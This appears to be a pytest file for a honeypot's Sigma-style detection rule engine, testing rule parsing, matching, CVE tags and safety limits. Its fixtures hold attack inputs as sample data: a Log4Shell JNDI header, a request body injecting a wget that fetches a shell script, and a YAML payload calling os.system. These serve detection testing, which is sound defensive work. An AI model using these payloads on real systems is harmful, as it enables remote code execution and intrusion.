"""Detection rule engine: Sigma subset parsing, matching and safety limits."""
import base64
import os
import sys

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "admin"))

from hpadmin.rules import RuleError, event_fields, parse_rule  # noqa: E402

HTTP_EV = {"proto": "http", "event": "request", "src_ip": "203.0.113.5", "method": "POST", "path": "/api/run",
           "target": "/api/run?x=1", "query": "x=1", "headers": [["User-Agent", "zgrab/0.x"],
                                                                 ["X-Api", "${jndi:ldap://e/a}"]],
           "body_b64": base64.b64encode(b"cmd=;wget http://198.51.100.1/x.sh").decode()}


def rule(det: str, extra: str = "") -> str:
    return f"title: t\nlogsource: {{product: obscura, service: http}}\ndetection:\n{det}\nlevel: high\n{extra}"


def test_match_contains_headers_and_body():
    r, _, _ = parse_rule(rule("  a:\n    header.x-api|contains: '${jndi:'\n  b:\n    body|re: 'wget\\s+http'\n"
                              "  condition: a and b"))
    assert r.match(event_fields(HTTP_EV))
    assert r.applies("https", "request") and not r.applies("ssh", "command")


def test_case_insensitive_and_not():
    r, _, _ = parse_rule(rule("  a:\n    method: post\n  f:\n    src_ip|cidr: 203.0.113.0/24\n  condition: a and not f"))
    assert not r.match(event_fields(HTTP_EV))


def test_one_of_and_all_modifier():
    r, _, _ = parse_rule(rule("  sel_a:\n    path|endswith: /nothing\n  sel_b:\n    body|contains|all: [wget, x.sh]\n"
                              "  condition: 1 of sel_*"))
    assert r.match(event_fields(HTTP_EV))


def test_cve_tags_and_validation():
    r, doc, _ = parse_rule(rule("  a:\n    path: /x\n  condition: a", "tags: [cve.2021-44228, attack.t1190]"))
    assert r.cves == ["CVE-2021-44228"] and doc["id"]
    with pytest.raises(RuleError):
        parse_rule(rule("  a:\n    path: /x\n  condition: a", "tags: [cve.21-1]"))


@pytest.mark.parametrize("bad", [
    "  a:\n    path|eval: x\n  condition: a",            # unknown modifier
    "  a:\n    path: x\n  condition: a and missing",     # unknown selection
    "  a:\n    path|re: '(a'\n  condition: a",            # invalid regex
    "  a:\n    path: x\n  condition: " + "(" * 40 + "a" + ")" * 40,  # too deep
])
def test_rejects_invalid(bad):
    with pytest.raises(RuleError):
        parse_rule(rule(bad))


def test_regex_is_linear_time():
    import time
    r, _, _ = parse_rule(rule("  a:\n    body|re: '(a+)+$'\n  condition: a"))
    ev = dict(HTTP_EV, body_b64=base64.b64encode(b"a" * 50000 + b"!").decode())
    t0 = time.monotonic()
    r.match(event_fields(ev))
    assert time.monotonic() - t0 < 1.0


def test_yaml_is_safe_loaded():
    with pytest.raises(RuleError):
        parse_rule("!!python/object/apply:os.system ['id']")
